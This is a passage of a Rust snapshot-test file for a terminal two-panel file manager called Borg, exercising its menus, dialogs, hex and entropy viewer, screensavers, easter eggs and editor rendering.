use std::{
    env,
    path::PathBuf,
    time::{Duration, Instant, SystemTime, UNIX_EPOCH},
};

use anyhow::{Context, Result};
use borg_core::{CaptureProgress, Keep, Motion, Msg, Preferences, Settings};
use borg_term::GridSize;
use borg_testkit::{Snapshot, Stage, describe};
use borg_vfs::{Entry, EntryKind};
use crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
use ratatui::buffer::Buffer;

const CLOCK: &str = "2026-01-15T12:00:00+00:00[UTC]";
/// Away from the turn of a minute, when the clock screensaver's digits are calm.
const MIDMINUTE: &str = "2026-01-15T12:00:30.2+00:00[UTC]";
const PARTICLES_AT_REST: Duration = Duration::from_secs(1);
const PARTICLES_ADRIFT: Duration = Duration::from_secs(10);
const THESEUS_REFITTING: Duration = Duration::from_secs(24);
const THESEUS_REFITTED: Duration = Duration::from_secs(50);
const RECENT: u64 = 1_768_037_400;
const OLD: u64 = 1_717_200_000;
const SIZE: GridSize = GridSize { cols: 90, rows: 22 };
const NARROW: GridSize = GridSize { cols: 44, rows: 12 };
const WIDE: GridSize = GridSize { cols: 150, rows: 12 };
const ENV_SCREENSHOTS: &str = "BORG_SCREENSHOTS";
const SCREENSHOT_DIR: &str = "ui";
const HOME: &str = "/home/me";
const QUIET: Preferences = Preferences::DEFAULT;
/// For tests that reach a file by its place in the listing, which `.env` would move.
const NO_HIDDEN: Preferences = Preferences { show_hidden: false, ..QUIET };
const RELEASES: usize = 40;
/// Alerts in a new log beside one Borg kept aside.
const KEPT_ASIDE_ALERTS: usize = 2;

fn at(secs: u64) -> Option<SystemTime> {
    Some(UNIX_EPOCH + Duration::from_secs(secs))
}

fn entry(name: &str, kind: EntryKind, size: u64, modified: u64, executable: bool) -> Entry {
    Entry {
        source: None,
        missing: false,
        usage: None,
        name: name.into(),
        kind,
        size,
        modified: at(modified),
        executable,
        permissions: 0o644,
    }
}

fn project() -> Vec<Entry> {
    vec![
        entry("src", EntryKind::Dir, 4096, RECENT, false),
        entry("docs", EntryKind::Dir, 4096, OLD, false),
        entry("target", EntryKind::Symlink { to_dir: true }, 12, RECENT, false),
        entry("Cargo.toml", EntryKind::File, 1_234, RECENT, false),
        entry("README.md", EntryKind::File, 48_213, OLD, false),
        entry("build.sh", EntryKind::File, 310, RECENT, true),
        entry("latest.log", EntryKind::Symlink { to_dir: false }, 9, RECENT, false),
        entry("日本語メモ.txt", EntryKind::File, 2_048, RECENT, false),
        entry("socket", EntryKind::Other, 0, OLD, false),
        entry(".env", EntryKind::File, 64, RECENT, false),
    ]
}

fn logs() -> Vec<Entry> {
    vec![
        entry("journal", EntryKind::Dir, 4096, RECENT, false),
        entry("syslog", EntryKind::File, 2_411_724, RECENT, false),
        entry("kern.log", EntryKind::File, 734_003, RECENT, false),
        entry("auth.log", EntryKind::File, 88_100, OLD, false),
        entry("dmesg.0", EntryKind::File, 5_368_709_120, OLD, false),
    ]
}

fn crew() -> Vec<Entry> {
    ["one", "two", "three", "four", "five", "six", "seven", "eight", "nine"]
        .iter()
        .map(|name| entry(&format!("{name}.drone"), EntryKind::File, 1_000, RECENT, false))
        .collect()
}

fn staged(motion: Motion, preferences: Preferences, left: Vec<Entry>, clock: &str) -> Result<Stage> {
    let settings = Settings { motion, preferences, ..Settings::default() };
    let mut stage = Stage::new(
        [PathBuf::from("/home/me/projects/borg"), PathBuf::from("/var/log")],
        [left, logs()],
        SIZE,
        settings,
        clock.parse()?,
    )?;
    stage.home = Some(PathBuf::from(HOME));
    Ok(stage)
}

fn stage(size: GridSize, motion: Motion) -> Result<Stage> {
    stage_with(size, motion, QUIET)
}

fn stage_with(size: GridSize, motion: Motion, preferences: Preferences) -> Result<Stage> {
    let settings = Settings { motion, preferences, ..Settings::default() };
    let mut stage = Stage::new(
        [PathBuf::from("/home/me/projects/borg"), PathBuf::from("/var/log")],
        [project(), logs()],
        size,
        settings,
        CLOCK.parse()?,
    )?;
    stage.home = Some(PathBuf::from(HOME));
    Ok(stage)
}

fn chars(c: &str) -> impl Iterator<Item = Msg> + '_ {
    c.chars().map(|c| key(KeyCode::Char(c)))
}

fn key(code: KeyCode) -> Msg {
    Msg::Key(KeyEvent::new(code, KeyModifiers::NONE))
}

fn ctrl(c: char) -> Msg {
    Msg::Key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::CONTROL))
}

fn check(name: &str, stage: &Stage, buffer: Buffer) -> Result<()> {
    check_with(name, stage, buffer, Vec::new())
}

fn check_with(name: &str, stage: &Stage, buffer: Buffer, placements: Vec<borg_gfx::Placement>) -> Result<()> {
    if let Some(dir) = env::var_os(ENV_SCREENSHOTS) {
        let path = PathBuf::from(dir).join(SCREENSHOT_DIR).join(name).with_extension("png");
        Snapshot::from_buffer(buffer.clone(), &stage.palette, None).with_placements(placements).save_png(&path)?;
    }
    insta::assert_snapshot!(name, describe(&buffer));
    Ok(())
}

#[test]
fn every_builtin_theme() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down));
    let ids: Vec<String> = stage.state.appearance.choices().iter().map(|t| t.id.clone()).collect();

    for (index, id) in ids.iter().enumerate() {
        stage.state.appearance.select(index, stage.started, Duration::ZERO);
        let buffer = stage.render(stage.started)?;
        check(&format!("theme_{id}"), &stage, buffer)?;
    }
    Ok(())
}

#[test]
fn theme_picker_overlay() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::F(9))).send(key(KeyCode::Down));
    let buffer = stage.render(stage.started)?;
    check("picker", &stage, buffer)
}

#[test]
fn shell_view_shows_terminal() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.shell(b"ls -1\r\n\x1b[1;34msrc\x1b[0m\r\nCargo.toml\r\n\x1b]133;A\x07$ \x1b]133;B\x07");
    stage.send(ctrl('o'));
    let buffer = stage.render(stage.started)?;
    check("shell_view", &stage, buffer)
}

#[test]
fn shell_switch_is_immediate() -> Result<()> {
    let mut stage = stage(SIZE, Motion::LOCAL)?;
    stage.shell(b"echo hi\r\nhi\r\n\x1b]133;A\x07$ \x1b]133;B\x07");
    stage.send(ctrl('o'));
    let midpoint = stage.started + Motion::LOCAL.fade / 2;
    let buffer = stage.render(midpoint)?;
    check("shell_switch_immediate", &stage, buffer)
}

#[test]
fn command_menu_open() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let index = borg_core::menus(&stage.state).iter().position(|menu| menu.title == "Command").unwrap();
    stage.send(Msg::Pointer(borg_core::Pointer::Menu(index)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Same folder in other panel")?;
    check("command_menu", &stage, buffer)
}

#[test]
fn command_menu_shows_where_freezing_stands() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.state.settings.preferences.process_watch = true;
    stage.state.settings.preferences.process_freeze = true;
    stage.state.alerts.log.watch.stage = Some(borg_core::FreezeStage::Review);
    let index = borg_core::menus(&stage.state).iter().position(|menu| menu.title == "Command").unwrap();
    stage.send(Msg::Pointer(borg_core::Pointer::Menu(index)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "waits for review")?;
    check("command_menu_freezing", &stage, buffer)
}

#[test]
fn narrow_terminal_drops_columns() -> Result<()> {
    let mut stage = stage(NARROW, Motion::STILL)?;
    let buffer = stage.render(stage.started)?;
    check("narrow", &stage, buffer)
}

#[test]
fn brief_listing_with_marks() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(Msg::Key(KeyEvent::new(KeyCode::Down, KeyModifiers::NONE)));
    stage.send(key(KeyCode::Insert)).send(key(KeyCode::Down)).send(key(KeyCode::Insert));
    stage.state.panels[0].set_mode(borg_core::ListingMode::Brief);
    let buffer = stage.render(stage.started)?;
    check("brief_marked", &stage, buffer)
}

#[test]
fn file_menu_open() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down));
    stage.send(key(KeyCode::F(2)));
    let buffer = stage.render(stage.started)?;
    check("file_menu", &stage, buffer)
}

/// The row of the screen that shows `needle`, and the column it starts at.
fn place_of(buffer: &Buffer, needle: &str) -> Result<(u16, u16)> {
    let text = describe(buffer);
    let (row, line) = text.lines().enumerate().find(|(_, line)| line.contains(needle)).context("the text on screen")?;
    let column = line[..line.find(needle).unwrap_or_default()].chars().count();
    Ok((u16::try_from(row)?, u16::try_from(column)?))
}

fn click(column: u16, row: u16) -> crossterm::event::MouseEvent {
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE }
}

/// Where the menu titled `title` is on the menu bar.
fn menu_index(stage: &Stage, title: &str) -> Result<usize> {
    borg_core::menus(&stage.state).iter().position(|menu| menu.title == title).context("the menu")
}

#[test]
fn a_menu_taller_than_the_screen_scrolls_and_a_click_takes_the_entry_shown() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::F(2))).send(key(KeyCode::End));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Quit")?;
    ensure_no_text(&buffer, "  View ")?;
    check("file_menu_scrolled", &stage, buffer.clone())?;
    let (row, column) = place_of(&buffer, "Quit")?;
    let quit = borg_core::menus(&stage.state)[menu_index(&stage, "File")?].entries.len() - 1;
    let msg = borg_ui::mouse_input(&stage.state, click(column, row), false, stage.started);
    anyhow::ensure!(matches!(msg, Some(Msg::Pointer(borg_core::Pointer::MenuItem(index))) if index == quit), "{msg:?}");
    Ok(())
}

#[test]
fn the_menu_bar_moves_to_show_a_menu_past_its_end_and_takes_clicks_where_its_titles_show() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::F(9))).send(key(KeyCode::Left));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Encryption")?;
    ensure_text(&buffer, "Create vault…")?;
    check("encryption_menu", &stage, buffer.clone())?;
    let (row, column) = place_of(&buffer, "Search")?;
    let msg = borg_ui::mouse_input(&stage.state, click(column, row), false, stage.started);
    let search = menu_index(&stage, "Search")?;
    anyhow::ensure!(matches!(msg, Some(Msg::Pointer(borg_core::Pointer::Menu(index))) if index == search), "{msg:?}");
    Ok(())
}

#[test]
fn context_menu_opens_where_a_right_click_lands_and_a_click_chooses_an_entry() -> Result<()> {
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = stage_with(SIZE, Motion::STILL, NO_HIDDEN)?;
    let at = |kind, column, row| MouseEvent { kind, column, row, modifiers: KeyModifiers::NONE };
    let right = at(MouseEventKind::Down(MouseButton::Right), 8, 6);
    let msg = borg_ui::mouse_input(&stage.state, right, false, stage.started);
    anyhow::ensure!(matches!(msg, Some(Msg::ContextMenu { .. })), "{msg:?}");
    stage.send(msg.unwrap());
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Copy folder path")?;
    check("context_menu", &stage, buffer)?;
    let copy_name = at(MouseEventKind::Down(MouseButton::Left), 12, 9);
    let msg = borg_ui::mouse_input(&stage.state, copy_name, false, stage.started);
    anyhow::ensure!(matches!(msg, Some(Msg::Pointer(borg_core::Pointer::MenuItem(1)))), "{msg:?}");
    let outside = at(MouseEventKind::Down(MouseButton::Right), SIZE.cols - 2, 2);
    let msg = borg_ui::mouse_input(&stage.state, outside, false, stage.started);
    anyhow::ensure!(matches!(msg, Some(Msg::Pointer(borg_core::Pointer::DismissMenu))), "{msg:?}");
    Ok(())
}

#[test]
fn copy_and_delete_dialogs() -> Result<()> {
    let mut stage = stage_with(SIZE, Motion::STILL, NO_HIDDEN)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down)).send(key(KeyCode::Down));
    stage.send(key(KeyCode::F(5)));
    let copy = stage.render(stage.started)?;
    check("copy_dialog", &stage, copy)?;

    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Char(' ')));
    let buffered = stage.render(stage.started)?;
    check("copy_dialog_hard_drive", &stage, buffered)?;

    stage.send(key(KeyCode::Esc)).send(key(KeyCode::F(8)));
    let delete = stage.render(stage.started)?;
    check("delete_dialog", &stage, delete)
}

#[test]
fn delete_dialog_with_its_size_and_the_programs_using_the_files() -> Result<()> {
    use borg_core::{DeleteFound, DeleteSize, FileHolder};
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::F(8)));
    let Some(borg_core::Overlay::Confirm(borg_core::Confirm {
        purpose: borg_core::ConfirmPurpose::Delete { check: Some(asked), .. },
        ..
    })) = &stage.state.overlay
    else {
        panic!("F8 on a folder here checks its files");
    };
    let id = asked.id;
    let size = DeleteSize { bytes: 3_435_973_837, files: 41_200, complete: false };
    let holders = ["postgres", "tail", "vim", "less", "rsync"]
        .into_iter()
        .zip(1..)
        .map(|(name, pid)| FileHolder { pid: 800 + pid, name: name.into() })
        .collect();
    stage.send(Msg::DeleteChecked { id, found: DeleteFound::Size(size) });
    stage.send(Msg::DeleteChecked { id, found: DeleteFound::Holders(Ok(holders)) });
    let buffer = stage.render(stage.started)?;
    check("delete_dialog_in_use", &stage, buffer)
}

#[test]
fn copy_dialog_keeps_shortcuts_visible_in_a_narrow_terminal() -> Result<()> {
    let mut stage = stage(NARROW, Motion::STILL)?;
    stage.send(key(KeyCode::Down)).send(key(KeyCode::F(5)));
    stage.send(key(KeyCode::Tab)).send(key(KeyCode::Char(' ')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Tab · Space check · Enter · Esc")?;
    check("copy_dialog_hard_drive_narrow", &stage, buffer)
}

#[test]
fn viewer_wraps_and_unwraps() -> Result<()> {
    use std::sync::Arc;

    let mut stage = stage(SIZE, Motion::STILL)?;
    let text: String = (1..=40)
        .map(|i| if i == 3 { format!("{i:>3} {}\n", "long ".repeat(30)) } else { format!("{i:>3} log line\n") })
        .collect();
    let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
    let pager = borg_view::Pager::new(Arc::new(text.into_bytes()), width, height)?;
    opened(&mut stage, borg_core::Viewer::new(PathBuf::from("/var/log/app.log"), borg_core::Content::Text(pager)));
    let wrapped = stage.render(stage.started)?;
    check("viewer_wrapped", &stage, wrapped)?;

    stage.send(key(KeyCode::Char('w'))).send(key(KeyCode::Right));
    let unwrapped = stage.render(stage.started)?;
    check("viewer_unwrapped", &stage, unwrapped)
}

/// Sends `msg`, running a search the viewer or the quick view asks for as the app does.
fn send_and_search(stage: &mut Stage, msg: Msg) {
    for effect in borg_core::update(&mut stage.state, msg, stage.started) {
        let borg_core::Effect::FindInPager { id, slot, query, from, direction, count } = effect else { continue };
        let Some(pager) = stage.state.pager(slot) else { continue };
        let found = borg_core::find_in(&*pager.source(), &query, from, direction, count, &|_| true);
        stage.send(Msg::FoundInPager { id, slot, found: found.map_err(|error| error.to_string()) });
    }
}

#[test]
fn viewer_marks_matches_and_steps_through_them() -> Result<()> {
    use std::sync::Arc;

    let mut stage = stage(SIZE, Motion::STILL)?;
    let text: String =
        (1..=60).map(|i| format!("{i:>3} GET /api/items/{} took {} ms\n", i * 37 % 100, i * 7 % 50)).collect();
    let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
    let pager = borg_view::Pager::new(Arc::new(text.into_bytes()), width, height)?;
    opened(&mut stage, borg_core::Viewer::new(PathBuf::from("/var/log/api.log"), borg_core::Content::Text(pager)));
    stage.send(key(KeyCode::F(7)));
    for msg in chars("took 4") {
        send_and_search(&mut stage, msg);
    }
    send_and_search(&mut stage, key(KeyCode::Enter));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "2 of 13")?;
    check("viewer_find", &stage, buffer)?;
    send_and_search(&mut stage, key(KeyCode::Esc));
    send_and_search(&mut stage, key(KeyCode::Char('n')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "3 of 13 · n next · N previous")?;
    check("viewer_find_closed", &stage, buffer)
}

/// A small made-up binary: a header, zeros, a table of offsets and the text of its help.
fn binary_sample() -> Vec<u8> {
    let mut bytes = b"BORGIMG\0\x01\x02\x00\x00\x10\x00\x00\x00".to_vec();
    bytes.extend([0; 40]);
    bytes.extend((0..24u8).flat_map(|i| [i.wrapping_mul(37), 0x80 | i, 0, 0]));
    bytes.extend(b"usage: tool [--verbose] <file>\n\tprints the image's header\n");
    bytes.extend((0..=255u8).rev());
    bytes
}

#[test]
fn viewer_shows_hex_rows_that_fit_the_width_and_marks_matches_in_both_columns() -> Result<()> {
    use std::sync::Arc;

    for (size, name) in [(SIZE, "viewer_hex"), (NARROW, "viewer_hex_narrow"), (WIDE, "viewer_hex_wide")] {
        let mut stage = stage(size, Motion::STILL)?;
        let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
        let pager = borg_view::Pager::new(Arc::new(binary_sample()), width, height)?;
        opened(
            &mut stage,
            borg_core::Viewer::new(PathBuf::from("/opt/tool/image.bin"), borg_core::Content::Text(pager)),
        );
        stage.send(key(KeyCode::Char('h')));
        let buffer = stage.render(stage.started)?;
        ensure_text(&buffer, "0000  42 4f 52 47")?;
        check(name, &stage, buffer)?;
    }

    let mut stage = stage(SIZE, Motion::STILL)?;
    let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
    let pager = borg_view::Pager::new(Arc::new(binary_sample()), width, height)?;
    opened(&mut stage, borg_core::Viewer::new(PathBuf::from("/opt/tool/image.bin"), borg_core::Content::Text(pager)));
    stage.send(key(KeyCode::Char('h'))).send(key(KeyCode::F(7)));
    for msg in chars("verbose") {
        send_and_search(&mut stage, msg);
    }
    send_and_search(&mut stage, key(KeyCode::Esc));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 of 1 · n next · N previous")?;
    check("viewer_hex_find", &stage, buffer)
}

/// Sends `msg`, reading the entropy the viewer asks for as the app does.
fn send_and_profile(stage: &mut Stage, msg: Msg) {
    for effect in borg_core::update(&mut stage.state, msg, stage.started) {
        let borg_core::Effect::ProfileViewer { id } = effect else { continue };
        let Some(borg_core::Content::Text(pager)) = stage.state.viewer.as_ref().map(|viewer| &viewer.content) else {
            continue;
        };
        let profile = borg_view::entropy::Profile::read(&*pager.source(), &|| true).map_err(|e| e.to_string());
        let profile = profile.and_then(|profile| profile.ok_or_else(|| "stopped".to_owned()));
        stage.send(Msg::ViewerProfiled { id, profile });
    }
}

/// A made-up packed program, a few 4 KiB blocks of each part: a header, code, zeros, a
/// compressed payload and the text of its help.
fn packed_sample() -> Vec<u8> {
    let block = borg_view::entropy::BLOCK as usize;
    let mut noise = 0x2545_f491_4f6c_dd1du64;
    let mut random = move || {
        noise ^= noise << 13;
        noise ^= noise >> 7;
        noise ^= noise << 17;
        noise as u8
    };
    let opcodes: Vec<u8> = (0x40..0x58).collect();
    let mut bytes = b"BORGPAK\0\x01\x02\x00\x00\x10\x00\x00\x00".to_vec();
    bytes.resize(block, 0);
    bytes.extend((0..4 * block).map(|_| opcodes[usize::from(random()) % opcodes.len()]));
    bytes.extend(vec![0; 2 * block]);
    bytes.extend((0..6 * block).map(|_| random()));
    bytes.extend(b"usage: tool [--verbose] <file>\n".iter().cycle().take(3 * block));
    bytes
}

#[test]
fn viewer_hex_rows_show_the_files_entropy_beside_them() -> Result<()> {
    use std::sync::Arc;

    let mut stage = stage(SIZE, Motion::STILL)?;
    let path = PathBuf::from("/opt/tool/tool.pak");
    let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
    let pager = borg_view::Pager::for_path(Arc::new(packed_sample()), &path, width, height)?;
    stage.state.opening = Some(path.clone());
    send_and_profile(&mut stage, Msg::Opened(borg_core::Viewer::new(path, borg_core::Content::Text(pager))));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "hex · entropy 0.03, low")?;
    check("viewer_hex_entropy", &stage, buffer)?;

    send_and_profile(&mut stage, key(KeyCode::Char(']')));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "7000  ")?;
    ensure_text(&buffer, ", high")?;
    check("viewer_hex_entropy_high", &stage, buffer)?;

    let classic = stage.state.appearance.choices().iter().position(|c| c.id == "classic").unwrap();
    stage.state.appearance.select(classic, stage.started, Duration::ZERO);
    let buffer = stage.render(stage.started)?;
    check("viewer_hex_entropy_classic", &stage, buffer)?;

    let click = crossterm::event::MouseEvent {
        kind: crossterm::event::MouseEventKind::Down(crossterm::event::MouseButton::Left),
        column: SIZE.cols - 1,
        row: SIZE.rows - 4,
        modifiers: crossterm::event::KeyModifiers::NONE,
    };
    let msg = borg_ui::mouse_input(&stage.state, click, false, stage.started);
    anyhow::ensure!(
        matches!(msg, Some(Msg::Pointer(borg_core::Pointer::EntropyStrip { cell: 18, cells: 21 }))),
        "{msg:?}"
    );
    stage.send(msg.unwrap());
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "db60  ")?;
    for (cols, rows) in [(0, 0), (1, 1), (12, 6), (44, 14)] {
        stage.send(Msg::Resize { cols, rows });
        stage.render(stage.started)?;
    }
    Ok(())
}

#[test]
fn viewer_lays_out_json_written_on_one_line() -> Result<()> {
    use std::sync::Arc;

    let mut stage = stage(SIZE, Motion::STILL)?;
    let json = r#"{"service":"api","port":8080,"tls":{"enabled":true,"cert":"/etc/api/cert.pem"},"routes":[{"path":"/items","methods":["GET","POST"]},{"path":"/health","methods":[]}],"retries":3,"timeout":2.5,"owner":null}"#;
    let path = PathBuf::from("/srv/api/config.json");
    let (width, height) = borg_core::viewer_size(stage.state.cols, stage.state.rows);
    let pager = borg_view::Pager::for_path(Arc::new(json.as_bytes().to_vec()), &path, width, height)?;
    opened(&mut stage, borg_core::Viewer::new(path, borg_core::Content::Text(pager)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "s source/pretty")?;
    ensure_text(&buffer, r#"      "methods": ["#)?;
    check("viewer_json", &stage, buffer)
}

#[test]
fn widened_left_panel() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    let widen = KeyEvent::new(KeyCode::Right, KeyModifiers::ALT | KeyModifiers::SHIFT);
    (0..6).for_each(|_| {
        stage.send(Msg::Key(widen));
    });
    let buffer = stage.render(stage.started)?;
    check("widened", &stage, buffer)
}

#[test]
fn about_screen_and_cube_unlock() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::F(1)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Resistance is futile.")?;
    check("about", &stage, buffer)?;

    chars("borg").for_each(|msg| {
        stage.send(msg);
    });
    let unlocked = stage.state.appearance.choices().iter().any(|choice| choice.id == "cube");
    anyhow::ensure!(unlocked, "typing borg in About must unlock the cube theme");
    let cube = stage.state.appearance.choices().len() - 1;
    stage.send(key(KeyCode::Esc));
    stage.state.appearance.select(cube, stage.started, Duration::ZERO);
    let buffer = stage.render(stage.started)?;
    check("theme_cube", &stage, buffer)
}

#[test]
fn konami_code_starts_glyph_rain() -> Result<()> {
    let mut stage = stage(SIZE, Motion::STILL)?;
    stage.send(key(KeyCode::F(1)));
    [
        KeyCode::Up,
        KeyCode::Up,
        KeyCode::Down,
        KeyCode::Down,
        KeyCode::Left,
        KeyCode::Right,
        KeyCode::Left,
        KeyCode::Right,
    ]
    .into_iter()
    .map(key)
    .chain(chars("ba"))
    .for_each(|msg| {
        stage.send(msg);
    });
    anyhow::ensure!(stage.state.raining(stage.started), "konami must start the rain");
    let buffer = stage.render(stage.started + Duration::from_millis(1500))?;
    check("about_rain", &stage, buffer)
}

#[test]
fn startup_intro_glitches_settles_and_gives_way_to_any_key() -> Result<()> {
    let mut stage = stage(SIZE, Motion::LOCAL)?;
    stage.state.intro = Some(stage.started);
    let buffer = stage.render(stage.started + Duration::from_millis(120))?;
    check("intro_glitch", &stage, buffer)?;
    let settled =
        Snapshot::from_buffer(stage.render(stage.started + Duration::from_millis(1000))?, &stage.palette, None);
    anyhow::ensure!(settled.contains("██████  ██    ██ ██████  ██   ███"), "the logo settles:\n{}", settled.text());
    stage.send(key(KeyCode::Down));
    anyhow::ensure!(stage.state.intro.is_none(), "a key dismisses the intro");
    anyhow::ensure!(stage.state.active_panel().cursor() == 1, "and still reaches the panels");
    stage.state.intro = Some(stage.started);
    stage.state.settings.preferences.screensaver = true;
    stage.state.settings.screensaver_after = Duration::from_secs(1);
    let ended = stage.started + borg_core::INTRO;
    borg_core::update(&mut stage.state, Msg::Tick, ended);
    anyhow::ensure!(stage.state.intro.is_none(), "the intro ends on its own");
    anyhow::ensure!(!stage.state.screensaver, "the screensaver does not replace the intro");
    borg_core::update(&mut stage.state, Msg::Tick, ended + Duration::from_millis(900));
    anyhow::ensure!(!stage.state.screensaver, "idle time counts from when the panels appear");
    borg_core::update(&mut stage.state, Msg::Tick, ended + Duration::from_secs(1));
    anyhow::ensure!(stage.state.screensaver, "and the screensaver follows after the idle period");
    Ok(())
}

#[test]
fn screensaver_after_idle() -> Result<()> {
    let preferences = Preferences { screensaver: true, ..QUIET };
    let mut stage = staged(Motion::LOCAL, preferences, project(), CLOCK)?;
    stage.state.settings.screensaver_after = Duration::from_secs(5);
    let later = stage.started + Duration::from_secs(6);
    borg_core::update(&mut stage.state, Msg::Tick, later);
    anyhow::ensure!(stage.state.screensaver, "screensaver must start after the idle period");
    let buffer = stage.render(later)?;
    check("screensaver", &stage, buffer)?;
    stage.state.saver = borg_core::Saver::Glitch;
    let calm = Snapshot::from_buffer(stage.render(later)?, &stage.palette, None);
    anyhow::ensure!(calm.contains("c o m m a n d e r"), "the glitch screensaver shows the logo");
    let burst = (0..120)
        .map(|tenth| later + Duration::from_millis(100 * tenth))
        .find(|&at| {
            let shot = Snapshot::from_buffer(stage.render(at).unwrap(), &stage.palette, None);
            shot.text().chars().filter(|c| matches!(c, '▓' | '▒' | '░')).count() >= 40
        })
        .ok_or_else(|| anyhow::anyhow!("the glitch screensaver must burst within 12 seconds"))?;
    let buffer = stage.render(burst)?;
    check("screensaver_glitch", &stage, buffer)?;

    stage.state.saver = borg_core::Saver::Clock;
    stage.clock = MIDMINUTE.parse()?;
    let buffer = stage.render(later)?;
    ensure_text(&buffer, "2026-01-15")?;
    check("screensaver_clock", &stage, buffer)?;

    stage.state.saver = borg_core::Saver::Particles;
    let rest = Snapshot::from_buffer(stage.render(later + PARTICLES_AT_REST)?, &stage.palette, None);
    anyhow::ensure!(rest.contains("c o m m a n d e r"), "the particles start as the logo");
    let buffer = stage.render(later + PARTICLES_ADRIFT)?;
    check("screensaver_particles", &stage, buffer)?;

    stage.state.saver = borg_core::Saver::Theseus;
    let buffer = stage.render(later + THESEUS_REFITTING)?;
    check("screensaver_theseus", &stage, buffer)?;
    let buffer = stage.render(later + THESEUS_REFITTED)?;
    check("screensaver_theseus_refitted", &stage, buffer)?;

    borg_core::update(&mut stage.state, key(KeyCode::Char('x')), later);
    anyhow::ensure!(!stage.state.screensaver, "a key must wake the screensaver");
    Ok(())
}

#[test]
fn seven_of_nine_and_assimilation() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, crew(), CLOCK)?;
    stage.send(key(KeyCode::Down));
    (0..7).for_each(|_| {
        stage.send(key(KeyCode::Insert));
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Seven of Nine")?;
    check("seven_of_nine", &stage, buffer)?;

    stage.send(key(KeyCode::Insert)).send(key(KeyCode::Insert));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "all 9 assimilated")
}

#[test]
fn editor_shows_highlighted_code_numbers_selection_and_a_find_bar() -> Result<()> {
    let mut stage = staged(Motion::STILL, QUIET, Vec::new(), CLOCK)?;
    let text = "fn main() {\n\tlet name = \"Borg\";\n    println!(\"{name}\");\n}\n";
    let stamp = borg_core::FileStamp { len: text.len() as u64, modified: None, inode: 1 };
    let file = borg_core::EditorFile { path: "/home/me/projects/borg/src/main.rs".into(), text: text.into(), stamp };
    borg_core::update(&mut stage.state, Msg::EditorOpened(borg_core::EditorSlot::Screen, Ok(file)), stage.started);
    stage.send(key(KeyCode::Down)).send(Msg::Key(KeyEvent::new(KeyCode::End, KeyModifiers::SHIFT)));
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "Ln 2, Col 20")?;
    check("editor", &stage, buffer)?;
    stage.send(ctrl('f')).send(ctrl('u'));
    chars("name").for_each(|msg| {
        stage.send(msg);
    });
    let buffer = stage.render(stage.started)?;
    ensure_text(&buffer, "1 of 2")?;
    check("editor_find", &stage, buffer)
}

#[test]
fn editor_takes_clicks_in_the_text_its_status_line_and_its_dialogs() -> Result<()> {
    use borg_core::Pointer;
    use crossterm::event::{MouseButton, MouseEvent, MouseEventKind};
    let mut stage = staged(Motion::STILL, QUIET, Vec::new(), CLOCK)?;
    let text = "cat Cat\ncat dog\n";
    let stamp = borg_core::FileStamp { len: text.len() as u64, modified: None, inode: 1 };
    let file = borg_core::EditorFile { path: "/home/me/projects/borg/notes.txt".into(), text: text.into(), stamp };
    borg_core::update(&mut stage.state, Msg::EditorOpened(borg_core::EditorSlot::Screen, Ok(file)), stage.started);
    let click = |screen: &Snapshot, text: &str| {
        let (column, row) =
            screen.find(text).unwrap_or_else(|| panic!("{text} on screen\n{}", screen.lines().join("\n")));
        MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column, row, modifiers: KeyModifiers::NONE }
    };
    let hit = |stage: &Stage, event, double| borg_ui::mouse_input(&stage.state, event, double, stage.started);
    let screen = Snapshot::from_buffer(stage.render(stage.started)?, &stage.palette, None);
    let at_dog = click(&screen, "dog");
